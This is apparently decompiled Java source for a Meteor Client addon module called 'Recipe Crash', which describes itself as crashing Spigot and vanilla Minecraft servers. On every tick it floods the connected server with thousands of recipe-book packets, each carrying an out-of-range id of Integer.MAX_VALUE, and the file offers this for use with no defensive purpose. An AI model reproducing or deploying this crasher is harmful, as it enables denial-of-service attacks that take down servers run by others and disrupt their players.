package com.x310.clarity.modules.crashers;

import com.x310.clarity.Main;
import meteordevelopment.meteorclient.events.game.GameLeftEvent;
import meteordevelopment.meteorclient.events.world.TickEvent;
import meteordevelopment.meteorclient.settings.BoolSetting;
import meteordevelopment.meteorclient.settings.IntSetting;
import meteordevelopment.meteorclient.settings.Setting;
import meteordevelopment.meteorclient.settings.SettingGroup;
import meteordevelopment.meteorclient.systems.modules.Module;
import meteordevelopment.orbit.EventHandler;
import net.minecraft.class_10298;
import net.minecraft.class_2853;
import net.minecraft.class_634;

public class RecipeCrash extends Module {
   private final SettingGroup sg;
   private final Setting<Boolean> disableOnLeave;
   private final Setting<Integer> buffer;

   public RecipeCrash() {
      super(Main.CRASH_GROUP, "Recipe Crash", "Crashes Spigot & Vanilla Servers");
      this.sg = this.settings.createGroup("recipe");
      this.disableOnLeave = this.sg.add(((BoolSetting.Builder)((BoolSetting.Builder)((BoolSetting.Builder)(new BoolSetting.Builder()).name("disable-on-leave")).description("Disables spam when you leave a server.")).defaultValue(true)).build());
      this.buffer = this.sg.add(((IntSetting.Builder)((IntSetting.Builder)((IntSetting.Builder)(new IntSetting.Builder()).name("Amount")).description("Amount of packets to send every tick")).defaultValue(3000)).min(1).max(100000).sliderMax(100000).build());
   }

   @EventHandler
   private void onGameLeft(GameLeftEvent event) {
      if ((Boolean)this.disableOnLeave.get()) {
         this.toggle();
      }

   }

   @EventHandler
   private void onTick(TickEvent.Post event) {
      if (this.mc.field_1724 != null && this.mc.method_1562() != null) {
         class_634 handler = this.mc.method_1562();

         for(int i = 0; i < (Integer)this.buffer.get(); ++i) {
            class_10298 ohio = new class_10298(Integer.MAX_VALUE);
            handler.method_52787(new class_2853(ohio));
         }

      }
   }
}
